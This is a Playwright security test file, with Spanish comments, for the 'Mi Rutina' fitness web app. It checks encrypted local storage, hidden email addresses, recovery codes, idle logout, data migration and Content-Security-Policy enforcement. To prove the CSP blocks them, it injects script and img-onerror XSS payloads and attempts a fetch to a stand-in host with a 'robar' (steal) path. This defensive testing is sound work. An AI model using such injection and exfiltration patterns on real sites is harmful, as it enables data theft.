// Pruebas de seguridad de Mi Rutina web: datos cifrados, sin correo/celular a la vista, migración de
// datos antiguos, CSP que bloquea código inyectado, cierre por inactividad y huellas de la CSP al día.
const { chromium } = require('playwright');
const fs = require('fs'), path = require('path');
const { politica } = require('../herramientas/actualizar-seguridad.js');

const entrarCon = async (pg, contacto) => { await pg.fill('#acceso', contacto); await pg.click('#formAcceso button[type=submit]'); await pg.waitForSelector('#formEntrar'); };
module.exports = async (BASE, FOTOS) => {
  const r = [];
  const ok = (n, c, d) => r.push((c ? 'OK    ' : 'FALLA ') + n + (d !== undefined ? '  [' + d + ']' : ''));
  const b = await chromium.launch();

  // 1. La CSP de index.html corresponde al código actual
  const html = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
  const meta = (html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)">/) || [])[1];
  ok('La CSP de index.html está al día (si falla: npm run seguridad)', meta === politica(html));
  const headers = fs.readFileSync(path.join(__dirname, '..', '_headers'), 'utf8');
  ok('_headers trae la misma CSP para Cloudflare', headers.includes(politica(html)));

  // 2. Datos cifrados y sin correo a la vista
  const ctx = await b.newContext(); const p = await ctx.newPage(); const errores = [];
  p.on('pageerror', (e) => errores.push(e.message));
  await p.goto(BASE + '/');
  await p.fill('#acceso', 'privado.total@correo.cl'); await p.click('#formAcceso button[type=submit]');
  await p.fill('#clave', 'Secreta2026x'); await p.fill('#clave2', 'Secreta2026x');
  for (const c of ['#cEdad', '#cTerminos', '#cSalud']) await p.check(c);
  await p.click('#formCrear button[type=submit]'); await p.waitForSelector('#codigoMostrado');
  const codigo = await p.textContent('#codigoMostrado');
  await p.click('[data-action=codigo-listo]'); await p.waitForFunction(() => estado !== null); await p.waitForSelector('[data-tour=saltar]'); await p.click('[data-tour=saltar]');
  await p.evaluate(() => { estado.usuario.nombre = 'Valentina'; estado.usuario.apellido = 'Secreta'; estado.usuario.peso = 61.5;
    estado.rutinas.push({ nombre: 'RUTINA PRIVADA', objetivo: 'X', ejercicios: [{ grupo: 'G', nombre: 'SENTADILLA BULGARA', series: 3, objetivo: '10' }] }); return guardar(); });
  const almacenado = await p.evaluate(() => Object.keys(localStorage).map((k) => k + '=' + localStorage.getItem(k)).join('\n'));
  ok('Nada legible en el navegador: ni correo, ni nombre, ni peso, ni rutinas, ni contraseña',
    !/privado\.total|Valentina|Secreta2026x|SENTADILLA|RUTINA PRIVADA|61\.5/.test(almacenado));
  ok('Los datos quedan como texto cifrado (AES-256-GCM)', /"cifrado":"mr1:[zn]:/.test(almacenado));
  ok('El perfil se identifica con un hash', /"h:[0-9a-f]{64}"/.test(almacenado) && !/correo:/.test(almacenado));

  // 3. Al cerrar sesión y volver, no se listan perfiles; escribiendo el correo se entra y se descifra bien
  await p.evaluate(() => cerrarSesion()); await p.reload();
  const pantalla = await p.textContent('.acceso');
  ok('La pantalla de inicio no muestra los perfiles guardados', !(await p.$('.perfil-btn, .perfiles')) && !pantalla.includes('p•••@correo.cl') && !pantalla.includes('privado.total') && !pantalla.includes('Perfiles en este dispositivo'));
  await entrarCon(p, 'privado.total@correo.cl');
  await p.fill('#clave', 'Secreta2026x'); await p.click('#formEntrar button[type=submit]'); await p.waitForFunction(() => estado !== null);
  ok('Con la contraseña se recuperan los datos', await p.evaluate(() => estado.usuario.nombre === 'Valentina' && estado.rutinas.length === 1));

  // 4. Recuperar con el código mantiene los datos
  await p.evaluate(() => cerrarSesion()); await entrarCon(p, 'privado.total@correo.cl');
  await p.click('[data-action=olvide-clave]');
  await p.fill('#codigoRec', codigo); await p.fill('#clave', 'NuevaLlave77'); await p.fill('#clave2', 'NuevaLlave77');
  await p.click('#formRecuperar button[type=submit]'); await p.waitForSelector('#codigoMostrado');
  await p.click('[data-action=codigo-listo]'); await p.waitForFunction(() => estado !== null);
  ok('Con el código de recuperación también se recuperan los datos', await p.evaluate(() => estado.usuario.peso === 61.5));

  // 5. La CSP bloquea código inyectado
  await p.evaluate(() => { window.__inyectado = 0; const s = document.createElement('script'); s.textContent = 'window.__inyectado = 1'; document.body.appendChild(s);
    const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.__inyectado = 2">'; document.body.appendChild(d); });
  await p.waitForTimeout(400);
  ok('La CSP bloquea scripts y eventos inyectados', await p.evaluate(() => window.__inyectado === 0));
  ok('Las estadísticas de visitas no se cargan fuera del sitio publicado', await p.evaluate(() => !document.querySelector('script[src*="cloudflareinsights"]')));
  ok('La CSP solo autoriza el dominio de estadísticas de Cloudflare', await p.evaluate(() => { const c = document.querySelector('meta[http-equiv="Content-Security-Policy"]').content;
    return c.includes("connect-src 'self' https://cloudflareinsights.com;") && c.includes(' https://static.cloudflareinsights.com;'); }));
  const salida = await p.evaluate(async () => { try { await fetch('https://example.com/robar?d=1'); return 'enviado'; } catch (e) { return 'bloqueado'; } });
  ok('La CSP bloquea enviar datos a otros servidores', salida === 'bloqueado');

  // 6. Cierre por inactividad
  await p.evaluate(() => { ultimaActividad = Date.now() - 21 * 60 * 1000; });
  await p.waitForFunction(() => estado === null, null, { timeout: 40000 }).catch(() => {});
  ok('La sesión se cierra sola tras 20 minutos sin uso', await p.evaluate(() => estado === null && !!document.getElementById('acceso')));
  ok('Sin errores de JavaScript', !errores.length, errores.join(' | '));

  // 7. Migración de datos de la versión anterior (sin cifrar y con el correo a la vista)
  const vieja = await b.newContext(); const pv = await vieja.newPage();
  await pv.goto(BASE + '/');
  await pv.evaluate(async () => {
    const sal = crypto.getRandomValues(new Uint8Array(16));
    const k = await crypto.subtle.importKey('raw', new TextEncoder().encode('Antigua2026'), 'PBKDF2', false, ['deriveBits']);
    const h = new Uint8Array(await crypto.subtle.deriveBits({ name: 'PBKDF2', hash: 'SHA-256', salt: sal, iterations: 210000 }, k, 256));
    const b64 = (u) => btoa(String.fromCharCode(...u));
    localStorage.setItem('mirutina-credenciales', JSON.stringify({ 'correo:antiguo@correo.cl': { sal: b64(sal), hash: b64(h), fallidos: 0 } }));
    localStorage.setItem('mirutina-web-v3', JSON.stringify({ perfiles: { 'correo:antiguo@correo.cl': { tipo: 'correo', valor: 'antiguo@correo.cl', creado: '2026-11-01',
      consentimiento: { version: '1.0', fecha: '2026-11-01', mayorDeEdad: true, datosSalud: true },
      datos: { usuario: { correo: 'antiguo@correo.cl', nombre: 'Rodrigo', peso: 80 }, rutinas: [{ nombre: 'PIERNA VIEJA', objetivo: 'X', ejercicios: [] }], historial: [] } } }, activo: null, ultimo: 'antiguo@correo.cl' }));
  });
  await pv.reload();
  await pv.fill('#acceso', 'antiguo@correo.cl'); await pv.click('#formAcceso button[type=submit]');
  await pv.waitForSelector('#formEntrar'); await pv.fill('#clave', 'Antigua2026'); await pv.click('#formEntrar button[type=submit]');
  await pv.waitForSelector('#codigoMostrado');
  ok('Perfil antiguo: al entrar recibe un código de recuperación nuevo', /^[A-Z2-9]{4}-/.test(await pv.textContent('#codigoMostrado')));
  await pv.click('[data-action=codigo-listo]'); await pv.waitForFunction(() => estado !== null);
  await pv.evaluate(() => colaGuardado); // espera el primer guardado cifrado
  const despues = await pv.evaluate(() => Object.values(localStorage).join('\n'));
  ok('Perfil antiguo: sus datos se conservan', await pv.evaluate(() => estado.usuario.nombre === 'Rodrigo' && estado.rutinas[0].nombre === 'PIERNA VIEJA'));
  ok('Perfil antiguo: queda cifrado y sin el correo a la vista', !/antiguo@correo|Rodrigo|PIERNA VIEJA/.test(despues) && /mr1:/.test(despues), despues.length + ' caracteres');

  await b.close();
  console.log(r.join('\n'));
  return r.filter((x) => x.startsWith('FALLA')).length;
};
